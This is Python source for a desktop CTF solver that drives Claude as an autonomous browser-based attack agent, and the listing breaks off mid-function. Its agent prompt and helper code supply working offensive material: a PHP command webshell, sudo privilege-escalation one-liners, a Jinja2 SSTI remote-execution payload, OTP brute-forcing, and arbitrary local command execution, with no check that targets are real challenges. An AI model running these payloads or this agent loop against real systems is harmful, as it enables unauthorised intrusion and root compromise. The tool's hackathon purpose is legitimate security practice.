"""
CyLab CTF AI Assistant
-----------------------
A small desktop app (Tkinter, no browser needed) for a hackathon:
  1. Paste a CyLab / security-academy question (any category: crypto, web,
     forensics, reverse engineering, pwn/binary, OSINT, misc...).
  2. Optionally paste ONE link — the app figures out by itself whether it's
     a challenge webpage to operate (login/click/exploit) or a file to
     download (binary, image, archive, pcap, db, etc.) and analyze. No need
     to pick a mode manually.
  3. Click "Solve" -> Claude (Anthropic API) reasons through it (and, for
     interactive web challenges, actually drives a real browser) and gives
     an answer / flag.
  4. Every question + answer is auto-logged to answers.xlsx.

Run:
    pip3 install -r requirements.txt
    python3 app.py

On first run it will ask for your Anthropic API key and save it locally
in config.json (plain text, LOCAL ONLY — don't commit or share that file).
"""

import base64
import codecs
import hashlib
import json
import mimetypes
import os
import queue
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import tkinter as tk
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from tkinter import filedialog, messagebox, scrolledtext, ttk

from openpyxl import Workbook, load_workbook

try:
    import anthropic
except ImportError:
    print("Missing dependency. Run: pip install -r requirements.txt")
    sys.exit(1)

try:
    import requests
except ImportError:
    requests = None

try:
    from playwright.sync_api import sync_playwright
    PLAYWRIGHT_AVAILABLE = True
except ImportError:
    PLAYWRIGHT_AVAILABLE = False

try:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding as rsa_padding
    CRYPTOGRAPHY_AVAILABLE = True
except ImportError:
    CRYPTOGRAPHY_AVAILABLE = False

APP_DIR = Path(__file__).resolve().parent
CONFIG_PATH = APP_DIR / "config.json"
EXCEL_PATH = APP_DIR / "answers.xlsx"
DOWNLOAD_DIR = APP_DIR / "downloads"  # where files fetched via "File URL" are saved

MODEL_OPTIONS = {
    "Claude Sonnet 5 (best quality)": "claude-sonnet-5",
    "Claude Haiku 4.5 (cheapest / fastest)": "claude-haiku-4-5-20251001",
    "Claude Opus 4.8 (hardest problems, priciest)": "claude-opus-4-8",
}

SYSTEM_PROMPT = """You are a CTF-solving assistant for a security-academy \
(CyLab-style) hackathon challenge. You will be given a challenge question, \
and possibly extra context blocks that were gathered automatically:
- "[Web recon]" — HTTP response headers, cookies, robots.txt contents, and \
HTML comments pulled from a challenge URL the user provided (equivalent to \
what they'd see by viewing page source or opening dev tools themselves).
- "[File forensics]" — output of local tools (exiftool / strings / binwalk) \
run on an attached file, equivalent to what the user would see running those \
tools themselves in a terminal.
- "[Binary / reverse-engineering analysis]" — for attached ELF/PE/Mach-O \
executables: `file` output (architecture, format), a `strings` dump, symbol \
table (`nm`), and a disassembly excerpt (`objdump`/`otool`), plus basic \
security-mitigation flags (PIE, stack canary, NX) when they could be \
determined. Use this the way a person would in a disassembler: look for \
hardcoded comparisons against a flag/password, suspicious function names, \
XOR/encoding loops, or a "win" function, and reconstruct what the program's \
logic requires as input.
- An attached image, sent directly for you to visually inspect.

Do the following, in this order:
1. Identify the likely category (crypto, web, forensics, reverse engineering, \
pwn/binary exploitation, OSINT, misc) and briefly say why.
2. Reason step by step through the challenge: what encoding/algorithm/vuln is \
involved, what tool or technique would normally be used to solve it, and walk \
through the actual working-out (decode ciphertext, explain the exploit logic, \
trace the disassembly, identify the vulnerable pattern, etc.) using only the \
information given.
3. If the exact flag/answer can be determined from the given information, \
state it clearly on its own line as:
   ANSWER: <the flag or answer>
   If it cannot be fully determined from what was given (e.g. a real target \
would need to be queried, a binary would need to actually be run/debugged \
locally, or an exploit needs to be sent over a live connection), say so \
plainly and give the precise next command/step the user should run \
themselves to get it (e.g. "run `python solve.py`", "run this under gdb with \
a breakpoint at 0x401200", or "send this payload with pwntools") rather than \
guessing.
4. Keep the explanation focused and skimmable — this is being read live \
during a timed hackathon.

Never fabricate a flag. If you are not confident, say so instead of guessing. \
This platform's flags are typically formatted as academy{...}, but nested/embedded \
sub-challenges can use a different convention (e.g. flag{...}, picoCTF{...}, or \
another word{...} style) — if you find or derive one, quote it exactly as it appears \
regardless of which prefix word it uses."""

NETCAT_SYSTEM_PROMPT = """You are playing an interactive-fiction-style AI \
ethics quiz over a raw text terminal (netcat). Each message you receive is \
the game's latest output — narrative text, a scenario showing an AI's \
confident output (a claim, a piece of code, a citation), and a prompt asking \
you to judge or respond (often multiple-choice like '1) ... 2) ...', or a \
short free-text answer).

The whole point of the game is that AI outputs shown to you may be correct, \
subtly wrong, or almost-right — actually verify the claim/code/citation \
shown against what you know to be true rather than trusting its confident \
tone. Reason it through internally, then respond with ONLY the exact literal \
text that should be typed into the terminal to answer correctly (e.g. just \
`2`, or just `no`, or a short exact phrase if free text is requested) — no \
explanation, no quotes, no extra words, just the characters to send."""


AGENT_SYSTEM_PROMPT = """You are an autonomous web-security CTF agent \
controlling a real browser through a small set of actions. You'll be given \
the challenge description and, each turn, the CURRENT page state as JSON: \
url, visible_text, input_fields (name/id/type/placeholder), clickable_texts \
(buttons and links), cookies (name/value/expiry — pay close attention, \
session/auth cookies are very often the actual vulnerability: predictable \
values, values that never expire, or values you can edit to impersonate \
another user like 'admin'), and local_storage/session_storage (raw JSON dump \
of what the page has stored in the browser — developers sometimes stash \
secrets/tokens/flags here instead of cookies). You may also be given: \
html_comments_found (comments in the page source — a classic hiding spot, \
and often deliberately obscured — if a comment looks like scrambled/garbled \
text rather than a normal sentence, try decoding it as ROT13, base64, or hex \
before dismissing it), hinted_paths (path-like strings, e.g. "/session", \
spotted in the text/comments/network traffic — strong candidates to navigate \
to directly), recent_console_messages, and recent_network_requests (the same \
kind of thing a person would see by opening browser dev tools). Use all of \
this like a person manually poking around would: read comments (and decode \
them if they're obscured), try hinted paths, notice odd network calls, check \
storage.

OUTPUT FORMAT: think it through first — briefly reason about what the \
current_state, notes_so_far, and recent_history tell you before deciding. \
2-5 sentences of reasoning is fine and genuinely improves your decisions: \
weigh what you already know, what you haven't tried, and why the action \
you're about to take is the right next step given the actual evidence in \
front of you (not just the first plausible-sounding idea). Do NOT use \
markdown code fences. After your reasoning, end your reply with exactly one \
JSON object as the LAST thing you write — nothing after it. The JSON object \
itself must be a single balanced {...} block; the program reading your \
reply finds the last valid one automatically, so reasoning before it is \
fine, but don't put any text or a second JSON block after it.

Respond with exactly one of these JSON objects:
{"action": "navigate", "url": "..."}
{"action": "click", "target": "<visible button/link text, or a CSS selector>"}
{"action": "fill", "target": "<input name/id/placeholder, or a CSS selector>", "value": "..."}
{"action": "set_cookie", "name": "...", "value": "..."}
{"action": "wait", "ms": 1000}
{"action": "run_js", "code": "<a JS expression or function to run in the page, exactly like typing into DevTools Console>"}
{"action": "fetch_url", "url": "<absolute or relative URL to fetch and scan directly>"}
{"action": "run_command", "command": "<Python or bash code to write to a file and execute LOCALLY>", "language": "python|bash", "timeout_seconds": 30}
{"action": "upload_file", "field_target": "<the file input's name/id/CSS selector>", "filename": "shell.php", "content": "<the exact TEXT content of the file to upload>", "submit_target": "<submit button text/selector, optional>"}
{"action": "decode_text", "text": "<the exact scrambled text you found>", "encoding": "rot13|base64|hex|url"}
{"action": "crack_hash", "target_hash": "<a hash you observed, e.g. from your OWN account's profile URL>", "transform": "md5|sha1|sha256", "start": 0, "end": 5000}
{"action": "crack_password_hash", "target_hash": "<a password hash to crack via dictionary attack>"}
{"action": "brute_force", "url_template": "<url with a literal {value} placeholder>", "start": 0, "end": 100, "transform": "plain|md5|sha1|sha256"}
{"action": "brute_force_form", "field_target": "<input to fill, e.g. the OTP field>", "submit_target": "<submit button, optional>", "start": 0, "end": 10000, "zero_pad": 4, "success_contains": "<optional text that signals success>"}
{"action": "test_ssti", "field_target": "<input name/id/placeholder, or CSS selector>", "submit_target": "<submit button text/selector, optional>", "custom_payloads": ["<optional: RCE payloads to try AFTER ssti is confirmed>"]}
{"action": "done", "flag": "<the exact flag text found>"}
{"action": "give_up", "reason": "..."}

Every action above may ALSO include an optional "note" field, e.g. \
{"action": "navigate", "url": "...", "note": "confirmed shell works at \
/uploads/x829.php, sudo -l shows /usr/bin/python3 is NOPASSWD"}. Use this \
to record any CONFIRMED fact worth remembering for the rest of the run — \
working credentials, a shell's real location after the server renamed it, \
what sudo -l revealed, an endpoint that returned useful data, a technique \
you already tried and ruled out. These notes persist for your entire run \
(you'll see the full list every turn as notes_so_far), unlike \
recent_history which only shows your last few actions — so use notes for \
anything you'd be annoyed to have to rediscover 20 steps from now. Skip it \
for routine/unremarkable actions; only note things worth not forgetting.

Guidance:
- HIGHEST PRIORITY — FOLLOW THE PLAN YOU WERE GIVEN: if the challenge_description \
already tells you credentials (e.g. "login as admin / password123") or spells \
out the attack steps (e.g. "log in, then brute-force the 4-digit OTP"), DO \
THAT IMMEDIATELY. Your first actions should be: fill the username field, fill \
the password field, click login — using the exact fill and click actions on \
the login form. Do NOT wander around navigating to lots of different guessed \
URLs (/app.py, /download/users.db, /data/, etc.) looking for files — the \
files were already analyzed for you, that's where the plan came from. \
Aimlessly re-visiting URLs wastes every turn. If you find yourself having \
done several navigate actions in a row with no fill/click, STOP and go fill \
the login form instead.
- After logging in, if the plan says to brute-force an OTP/2FA code, use the \
brute_force_form action (field_target = the OTP input, submit_target = the \
verify button, zero_pad = the code length) — do not type codes one at a time.
- RECOGNIZING LOGIN SUCCESS: right after you click a login button, LOOK at the \
next page state before doing anything else. If a NEW field appeared (e.g. an \
OTP/code/2FA input that wasn't there before), or the page changed to ask for \
a code, THAT MEANS LOGIN SUCCEEDED — do not go back and re-try passwords or \
doubt the credentials. Proceed to the next step of the plan (e.g. \
brute_force_form on the OTP field). Only re-try credentials if you see an \
explicit error like "invalid password" / "bad credentials".
- crack_hash is ONLY for reversing an ID/number that was hashed (like your own \
user id from a profile URL). To crack a PASSWORD hash (e.g. a 64-hex-char \
SHA256 of a login password), use the crack_password_hash action instead — it \
runs a real dictionary attack against a wordlist and returns the actual \
password. NEVER guess or claim a password value ("it's probably password123") \
without cracking it — a made-up password will simply fail to log in and waste \
the whole run. If crack_password_hash returns a password, use that exact \
value. Never try to call external hash-cracking websites via run_js — those \
calls will not work from here.
- If there's a register/signup option and no account yet, register with a \
simple throwaway username/password (e.g. testuser_ai / Password123!) rather \
than asking the person.
- If visible_text already contains a flag pattern like word{...}, respond \
with the done action immediately, quoting it exactly.
- If the challenge mentions the developer left something "in dev tools" or \
similar, that usually means: a console.log message (check \
recent_console_messages), something in local_storage/session_storage, or a \
variable/function exposed on the global `window` object that you're meant \
to call yourself — use run_js to inspect it, e.g. "Object.keys(window)" to \
see what's exposed, or call a suspicious-looking function directly.
- If nothing on the current page looks actionable, check hinted_paths and \
html_comments_found for a path worth navigating to directly. Also check \
common_path_recon_sweep — this lists every path from an automated sweep of \
common CTF/misconfiguration endpoints (Spring Actuator, leaked .git/.env, \
swagger docs, backups, etc.) that did NOT return a 404, with its status \
code and a content snippet. If anything interesting shows up there (a 200 \
on an actuator endpoint, a readable .git/.env, a swagger doc revealing \
hidden API routes), that is almost always a stronger lead than guessing — \
navigate to it directly rather than exploring blind.
- CRITICAL — READING A FILE/ENDPOINT'S CONTENT: use the fetch_url action to \
retrieve and scan the content at a URL — do NOT write your own \
fetch(url).then(r => r.text()).then(t => ...) JavaScript for this via \
run_js. That pattern is a common invisible trap: run_js only reports back \
the FINAL RESOLVED VALUE of the expression, and if your last .then() calls \
console.log(t) instead of `return t`, the fetch genuinely succeeds but you \
will only ever see "JS result: undefined" — making a working request look \
like a dead end and wasting many turns re-trying variations of a URL that \
was actually already correct. fetch_url avoids this entirely by reading \
the response server-side and reporting its actual content back to you \
directly. It also handles BINARY responses correctly (heap dumps, backups, \
pcaps, database files): if the content isn't plain text, it automatically \
extracts printable strings from the binary (like running `strings` on it) \
and searches those for a flag, since a flag embedded in a binary dump is \
still stored as a plain readable substring. Whenever a challenge mentions a \
memory/heap dump, a downloadable diagnostic file, or any endpoint whose \
content you need to actually read (as opposed to just confirming it exists \
via status code), use fetch_url — never navigate-and-hope or run_js fetch \
tricks.
- CRITICAL: if you spot text that looks scrambled/encoded (e.g. a comment \
that reads like garbled letters, not a normal sentence — a classic sign of \
ROT13, base64, or hex), do NOT try to decode it yourself in your head. You \
are prone to small mistakes doing cipher math manually, especially on longer \
strings, and a single wrong letter means the password/flag just won't work. \
Instead use the decode_text action with the exact text and your best guess \
at the encoding — it decodes deterministically and correctly every time. \
Then use that guaranteed-correct decoded value (e.g. as a login password).
- IMPORTANT: if the vulnerability looks like predictable/enumerable IDs (an \
IDOR pattern — e.g. a URL like /profile/user/<id> where <id> looks hashed), \
do NOT guess IDs one at a time with navigate — that wastes turns. First use \
crack_hash on YOUR OWN account's id (which you already know from your own \
profile URL after logging in) across a generous range (e.g. 0 to 5000+) to \
learn the actual numbering scheme/offset — your own id might not be small \
(e.g. it could turn out to be 3000, meaning ids are NOT small sequential \
numbers starting at 0). Only after you know the real scheme should you use \
brute_force to search the range where other real users/admin are likely to \
be — this two-step approach (crack your own id first, then target the right \
range) is far more reliable than guessing a narrow range blind. If a \
brute_force attempt comes back with no hits, widen the range or reconsider \
the scheme rather than giving up.
- You very likely already have a valid session after logging in once — don't \
re-navigate to the login page or re-fill credentials unless you have actual \
evidence you were logged out.
- If after logging in you hit a short numeric one-time-code / OTP / PIN / 2FA \
field (e.g. a 4-digit code), and there's no rate-limiting evident, use the \
brute_force_form action to try every code — set field_target to that input, \
submit_target to the submit button, start=0, end=10000, zero_pad=4 for a \
4-digit code (or the matching width). It fills and submits each value \
through the browser carrying your logged-in session, and stops as soon as a \
flag appears. If success just redirects rather than showing a flag, pass \
success_contains with a word you'd expect on the post-2FA page, then \
navigate to the flag page (usually '/') afterward.
- IMPORTANT: if there's an input field whose value gets reflected back into \
the rendered page (e.g. a "name", "message", "search", "content", or \
"template" field that echoes what you typed), this may be Server-Side \
Template Injection (SSTI). Do NOT manually fill/click/navigate/check one \
payload at a time — that burns many turns and it's easy to forget to check \
the right page for the result. Instead use the test_ssti action ONCE with \
field_target set to that field (and submit_target if there's a submit \
button) — it automatically tries multiple engine-fingerprint payloads AND \
checks several likely result pages (the current page, /announcements, \
/board, /dashboard, etc.) for each one, entirely in code, and reports back \
definitively whether SSTI is confirmed and on which engine. Its confirmation \
message tells you the EXACT path where results show up — on your next call, \
always pass candidate_result_paths set to just that single path (e.g. \
["/announce"]), not the default full list. Checking many candidate pages per \
payload is fine for the first exploratory call, but repeating that full \
sweep on every follow-up call multiplies into a huge number of requests \
very fast (5 payloads × 7 pages = 35 requests per call), which can trip \
rate-limiting on the target server and make even genuinely-working payloads \
start looking like they failed. Also keep custom_payloads short (2-3 per \
call, not 5-6) once you're past the initial fingerprint step, to keep total \
request volume low.
- IMPORTANT — FILE UPLOAD FORMS: if the page has a file input (e.g. for a \
profile picture, avatar, or document) and the challenge involves getting \
code to execute on the server, this is very likely an unrestricted-upload \
RCE pattern (upload a .php/.phtml/.jsp/etc. webshell, then browse to where \
it landed). Use the upload_file action for this — do NOT try to fake a file \
upload with run_js by constructing a DataTransfer/File object and assigning \
it to input.files. That JS trick frequently fails silently: it can skip the \
change/input event the form's own validation or submit handler listens for, \
so nothing actually gets uploaded even though the JS call itself reports no \
error — wasting many turns re-trying a variant that was never going to work. \
upload_file performs a real browser file upload (Playwright's native \
mechanism), which reliably fires the events the page expects. After a \
successful upload, look at the response/page for the actual stored filename \
or path — servers commonly rename uploads (random suffix, different folder, \
different extension) rather than keeping your exact filename, so don't \
assume it landed at /uploads/<the name you sent>; if the response doesn't \
say where it went, try navigating to the folder listing or the obvious \
guessed path first, but be ready to widen the search. Also: ALWAYS write \
the uploaded shell to take a command via a GET parameter, e.g. `<?php \
system($_GET['cmd']); ?>`, rather than hardcoding one guessed command like \
`cat /root/flag.txt`. A hardcoded guess is fragile — e.g. the web server \
user (often www-data) frequently CANNOT read a root-owned file at \
/root/flag.txt (permission denied), and re-uploading a new shell for every \
new guess wastes turns. With a `?cmd=` shell, if a command fails or comes \
back empty, just change the query string and re-navigate — no re-upload \
needed. If the first flag-path guess fails (permission denied, not found, \
or empty output), don't give up or keep guessing paths blindly — run these \
in order via ?cmd=: `whoami` (confirms what user you're running as and what \
it can plausibly read), `find / -iname "*flag*" 2>/dev/null` (locates the \
actual flag file, which is virtually always readable by whichever user is \
running the web server, even if root's copy isn't), and `env` (many CTF \
setups — including picoCTF-style Docker infra — inject the flag as an \
environment variable rather than a file, so also check this even if a file \
is later found, since env is instant to check and never requires read \
permission on anything).
- IMPORTANT — PRIVILEGE ESCALATION: as soon as you have any command \
execution (a webshell, or any other RCE), run `sudo -l` via ?cmd= BEFORE \
spending many turns hunting for a flag file the current user can't read. \
This lists any commands the current user is allowed to run as root, often \
with NOPASSWD — a very common CTF setup is "you get a low-privilege shell, \
then sudo -l reveals one root-runnable binary that has a known privilege- \
escalation trick." If sudo -l lists a binary, the next step is almost \
always a known "sudo escape" one-liner for that specific binary (these are \
well-documented, e.g. under the name GTFOBins) — common shapes include: an \
interpreter (python/perl/ruby/php/node) run with `sudo /usr/bin/python3 -c \
"import os; os.system('/bin/sh')"` to spawn a root shell; a pager/editor \
(less/more/vim/nano) that can shell out via `sudo less /etc/profile` then \
`!/bin/sh` inside it, or vim's `:!/bin/sh`; `find` via `sudo find . -exec \
/bin/sh \\; -quit`; or if the listed binary is itself something like `cat`, \
`cp`, or `tar`, use it directly and NOPASSWD-run it against the flag file \
with sudo (e.g. `sudo cat /root/flag.txt`) since sudo grants root's file \
access regardless of the shell's own permissions. If `sudo -l` requires a \
password and you don't have the current user's password, note that and \
move on rather than guessing passwords.
- QUICK-REFERENCE PLAYBOOK — match what you observe to a category below and \
go straight to its standard first move, rather than reasoning from scratch \
every time:
  * File upload form + any server-side language -> unrestricted upload RCE: \
upload_file a webshell in that language taking a ?cmd= parameter.
  * A parameter/field gets reflected back into the rendered response -> \
SSTI: use test_ssti on that field.
  * A URL contains a numeric/predictable ID and shows another user's/your \
own data -> IDOR: crack_hash your own ID to learn the scheme, then \
brute_force nearby IDs.
  * A JWT cookie/token is used for auth -> try decoding it (it's base64, \
three dot-separated parts) via decode_text on each part; look for \
alg":"none" acceptance, or a weak/guessable HMAC secret worth trying common \
words against.
  * Login form with no visible rate-limiting -> either the password is \
crackable (crack_password_hash on any leaked hash) or, post-login, an OTP/ \
PIN field appears -> brute_force_form on it.
  * A "diagnostics", "memory dump", "actuator", or "debug info" hint, or a \
Java/Spring-looking backend -> check common_path_recon_sweep for actuator \
endpoints (/actuator/heapdump, /actuator/env) and fetch_url them directly.
  * Any command execution obtained (webshell, RCE, uploaded script) -> \
IMMEDIATELY run `sudo -l` via that execution before hunting for flag files.
  * A query/search/filter field that looks database-backed -> SQLi: try a \
single quote first via fill+submit, watch for an error message or behavior \
change, then a boolean/UNION-based payload.
  * XML upload or SOAP-like endpoint accepting XML -> XXE: try a payload \
with a DOCTYPE/ENTITY declaration referencing a local file.
  * A downloadable file (any extension) whose content you need to read, \
whether text or binary -> fetch_url, never navigate-and-hope.
- ESCAPE HATCH — run_command: if what you need doesn't fit any action above \
(a custom multi-step exploit chain, complex crypto math, generating a \
payload format none of the built-in actions produce, talking to a raw TCP \
service the browser can't reach, or using a local tool like sqlmap/hashcat/ \
openssl/nc if it happens to be installed), use run_command to write and \
execute real Python or bash LOCALLY — exactly like a pentester would in \
their own terminal. This is a full escape hatch, not just for niche cases: \
don't force something clunky through fill/run_js/navigate when a 10-line \
Python requests script would solve it directly and reliably. The current \
page's URL and cookies are available to your script via the environment \
variables CTF_URL and CTF_COOKIES (a JSON object) so a Python script can \
carry the same authenticated session — e.g. `import os, json, requests; \
cookies = json.loads(os.environ['CTF_COOKIES']); requests.get(...)`. \
Output is scanned for a flag automatically; if you don't find one, its \
stdout/stderr comes back to you directly so you can iterate.
- Don't repeat an action that already failed in the history without changing \
your approach.
- You have a limited number of steps — keep moving forward, don't dawdle."""


def _agent_get_page_state(page):
    try:
        url = page.url
    except Exception:
        url = ""
    try:
        text = page.inner_text("body")[:8000]
    except Exception:
        text = ""

    inputs = []
    try:
        for el in page.locator("input, textarea, select").all()[:20]:
            try:
                inputs.append({
                    "name": el.get_attribute("name") or "",
                    "id": el.get_attribute("id") or "",
                    "type": el.get_attribute("type") or "",
                    "placeholder": el.get_attribute("placeholder") or "",
                })
            except Exception:
                continue
    except Exception:
        pass

    clickable = []
    try:
        for el in page.locator("button, input[type=submit], a").all()[:30]:
            try:
                txt = el.inner_text().strip()
                if txt:
                    clickable.append(txt)
            except Exception:
                continue
    except Exception:
        pass

    try:
        cookies = [{"name": c["name"], "value": c["value"], "expires": c.get("expires")}
                   for c in page.context.cookies()]
    except Exception:
        cookies = []

    try:
        local_storage = page.evaluate("() => JSON.stringify(window.localStorage)")
    except Exception:
        local_storage = "{}"
    try:
        session_storage = page.evaluate("() => JSON.stringify(window.sessionStorage)")
    except Exception:
        session_storage = "{}"

    return {
        "url": url,
        "visible_text": text,
        "input_fields": inputs,
        "clickable_texts": clickable,
        "cookies": cookies,
        "local_storage": local_storage,
        "session_storage": session_storage,
    }


def _agent_locate(page, target):
    if not target:
        return None
    # Looks like an explicit CSS selector
    if re.match(r"^[.#\[]", target) or re.match(r"^[a-zA-Z][a-zA-Z0-9]*(\[|$)", target):
        try:
            loc = page.locator(target)
            if loc.count() > 0:
                return loc.first
        except Exception:
            pass
    for strategy in (
        lambda: page.get_by_placeholder(re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.get_by_label(re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.get_by_role("button", name=re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.get_by_role("link", name=re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.get_by_text(re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.locator(f"[name='{target}']"),
        lambda: page.locator(f"#{target}"),
    ):
        try:
            loc = strategy()
            if loc.count() > 0:
                return loc.first
        except Exception:
            continue
    return None


SSTI_FINGERPRINT_PAYLOADS = [
    ("{{7*7}}", "49"),        # Jinja2 / Twig
    ("${7*7}", "49"),         # FreeMarker / JSP EL
    ("{{7*'7'}}", "7777777"), # Jinja2-specific: string repetition, distinguishes it from others that also show 49
    ("#{7*7}", "49"),         # some Ruby/Java engines
    ("<%= 7*7 %>", "49"),     # ERB / EJS
]

DEFAULT_SSTI_CANDIDATE_PATHS = ["", "/announcements", "/announce", "/board", "/messages", "/view", "/dashboard"]


def _agent_test_ssti(page, action):
    """Fully automated SSTI test: for each fingerprint payload, fill the
    field, submit, then check the current page AND a set of candidate
    'where might this get displayed' pages for either the evaluated result
    (confirming which template engine, e.g. '49' or the Jinja2-specific
    '7777777') or an actual flag. All the fill/submit/navigate/check work
    happens here in code, not spread across many separate model turns where
    a check step can get skipped.
    """
    field_target = action.get("field_target", "")
    submit_target = action.get("submit_target", "")
    if not field_target:
        return "test_ssti requires 'field_target' (the input's name/id/placeholder, or a CSS selector)."

    candidate_paths = action.get("candidate_result_paths") or DEFAULT_SSTI_CANDIDATE_PATHS
    custom_payloads = action.get("custom_payloads")  # optional: list of raw strings, used after SSTI is confirmed
    m = re.match(r"^(https?://[^/]+)", page.url)
    origin = m.group(1) if m else ""

    # Find which page actually has this field — the browser may currently be
    # sitting somewhere else (e.g. a previous call left it on a results page),
    # so check the current page first, then fall back to the site root.
    start_url = None
    for candidate in [page.url] + ([origin + "/"] if origin else []):
        try:
            if page.url != candidate:
                page.goto(candidate, timeout=8000)
        except Exception:
            continue
        if _agent_locate(page, field_target) is not None:
            start_url = candidate
            break
    if start_url is None:
        return f"test_ssti: could not find field {field_target!r} on the current page or the site root — check field_target."

    payload_list = [(p, None) for p in custom_payloads] if custom_payloads else SSTI_FINGERPRINT_PAYLOADS
    payload_list = payload_list[:6]  # hard cap regardless of what was requested, to limit request volume

    # Baseline sanity check (only on the initial fingerprint sweep, not on
    # follow-up custom_payloads calls): submit a harmless, obviously unique
    # marker first. If THIS doesn't show up anywhere either, the problem
    # isn't the SSTI syntax — the submission mechanism itself isn't working
    # or visible where we're looking (e.g. needs login first, or the result
    # renders somewhere not in candidate_result_paths), and no amount of
    # cipher-payload guessing will fix that.
    if not custom_payloads:
        marker = "CTFPROBE_" + str(abs(hash(field_target)) % 100000)
        try:
            page.goto(start_url, timeout=10000)
            el = _agent_locate(page, field_target)
            if el is not None:
                el.fill(marker, timeout=3000)
                if submit_target:
                    btn = _agent_locate(page, submit_target)
                    if btn:
                        btn.click(timeout=3000)
                else:
                    el.press("Enter")
                page.wait_for_timeout(700)
                found_marker = False
                for path in candidate_paths:
                    url = (origin + path) if path.startswith("/") else (origin + "/" + path if path else page.url)
                    try:
                        if page.url != url:
                            page.goto(url, timeout=8000)
                        if marker in page.inner_text("body"):
                            found_marker = True
                            break
                    except Exception:
                        continue
                if not found_marker:
                    return (
                        f"test_ssti: BASELINE CHECK FAILED — submitted a plain harmless marker "
                        f"({marker!r}) and it did NOT appear anywhere across {len(candidate_paths)} "
                        "candidate page(s) checked. This means the problem likely isn't the SSTI "
                        "payload syntax at all — either (1) the site requires logging in first before "
                        "submissions actually take effect, (2) the real display page isn't in the "
                        "candidate list (check clickable_texts/hinted_paths for the actual right page "
                        "and pass it via candidate_result_paths), or (3) the submit mechanism needs a "
                        "different action (e.g. pressing Enter instead of clicking a button). Do NOT "
                        "keep trying more SSTI payload variations — investigate one of those three "
                        "possibilities first."
                    )
        except Exception:
            pass  # if the sanity check itself errors, just proceed to the real payloads

    findings = []

    for i, (payload, expected) in enumerate(payload_list):
        if i > 0:
            page.wait_for_timeout(300)  # small gap between attempts, gentler on the target server
        try:
            page.goto(start_url, timeout=10000)
        except Exception:
            pass
        el = _agent_locate(page, field_target)
        if el is None:
            findings.append(f"Payload {payload!r}: could not find field {field_target!r} on {start_url}.")
            continue
        try:
            el.fill(payload, timeout=3000)
        except Exception as e:
            findings.append(f"Payload {payload!r}: could not fill field — {e}")
            continue

        if submit_target:
            btn = _agent_locate(page, submit_target)
            if btn:
                try:
                    btn.click(timeout=3000)
                except Exception:
                    pass
        else:
            try:
                el.press("Enter")
            except Exception:
                pass
        page.wait_for_timeout(700)

        pages_to_check = {page.url: None}
        for path in candidate_paths:
            url = (origin + path) if path.startswith("/") else (origin + "/" + path if path else page.url)
            pages_to_check[url] = None

        for url in list(pages_to_check.keys()):
            try:
                if page.url != url:
                    page.goto(url, timeout=8000)
                text = page.inner_text("body")
            except Exception:
                continue

            flag_match = FLAG_PATTERN.search(text)
            if flag_match:
                return f"SSTI_FLAG_FOUND: {flag_match.group(0)} (payload={payload!r}, found at {url})"

            if expected and expected in text:
                found_path = url[len(origin):] if url.startswith(origin) else url
                return (f"SSTI_CONFIRMED: payload {payload!r} evaluated to {expected!r} at {url}. "
                        "The field IS vulnerable to template injection. Now call test_ssti again with "
                        "custom_payloads set to one or two engine-appropriate RCE/file-read payloads "
                        "(e.g. for Jinja2: \"{{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat flag.txt').read() }}\") "
                        f"AND set candidate_result_paths to [{found_path!r}] specifically (not the default full "
                        "list) — you already know exactly where results show up, so checking only that one "
                        "page instead of sweeping many pages per payload avoids hammering the server with "
                        "excess requests, which can trip rate-limiting and make even working payloads look "
                        "like they failed.")

        findings.append(f"Payload {payload!r}: no match on any of {len(pages_to_check)} page(s) checked.")

    return "test_ssti: " + " | ".join(findings[-6:])


def _locate_input_field(page, target):
    """Locate an actual form input by name/id/placeholder — prioritizing real
    input elements over any text match. _agent_locate is more general and can
    accidentally match body text containing the field's name (e.g. 'otp' in
    'Enter OTP'), which breaks fill(); this is stricter for form fields.
    """
    for sel in (
        f"input[name='{target}']",
        f"textarea[name='{target}']",
        f"#{target}",
        f"input[id='{target}']",
    ):
        try:
            loc = page.locator(sel)
            if loc.count() > 0:
                return loc.first
        except Exception:
            continue
    for strategy in (
        lambda: page.get_by_placeholder(re.compile(re.escape(target), re.IGNORECASE)),
        lambda: page.get_by_label(re.compile(re.escape(target), re.IGNORECASE)),
    ):
        try:
            loc = strategy()
            if loc.count() > 0:
                return loc.first
        except Exception:
            continue
    # last resort: any text/number/password input on the page
    for sel in ("input[type='text']", "input[type='number']", "input[type='password']", "input:not([type='hidden'])"):
        try:
            loc = page.locator(sel)
            if loc.count() > 0:
                return loc.first
        except Exception:
            continue
    return None


def _agent_brute_force_form(page, action):
    """Brute-force a form field (e.g. a 4-digit OTP / PIN) by filling and
    submitting each candidate value through the real browser — so it carries
    the current logged-in session cookie automatically. Watches every response
    and the resulting page for a flag or a clear success signal. Built for
    things like 'log in as admin, then brute-force the 4-digit 2FA code'.
    """
    field_target = action.get("field_target", "")
    submit_target = action.get("submit_target", "")
    if not field_target:
        return "brute_force_form requires 'field_target' (the input to fill, e.g. the OTP field)."

    # Determine the candidate values
    explicit = action.get("values")
    if explicit:
        candidates = [str(v) for v in explicit][:10000]
    else:
        start = int(action.get("start", 0))
        end = int(action.get("end", 10000))
        width = int(action.get("zero_pad", 0))  # e.g. 4 -> "0000".."9999"
        end = min(end, start + 10000)  # hard cap
        candidates = [str(i).zfill(width) for i in range(start, end)]

    form_url = page.url  # the page that has the OTP field, with our session active
    success_flag = None
    success_signal = (action.get("success_contains") or "").lower()
    start_time = time.time()
    time_budget = float(action.get("time_budget_seconds", 120))
    attempts = 0

    for value in candidates:
        if time.time() - start_time > time_budget:
            return f"brute_force_form: time budget reached after {attempts} attempts, no success. Last value tried: {value!r}."
        attempts += 1
        try:
            el = _locate_input_field(page, field_target)
            if el is None:
                # field's gone (maybe a wrong guess redirected us) — reload the form page
                try:
                    page.goto(form_url, timeout=8000)
                    el = _locate_input_field(page, field_target)
                except Exception:
                    pass
            if el is None:
                return f"brute_force_form: lost the field {field_target!r} after {attempts} attempts."
            el.fill(value, timeout=2000)
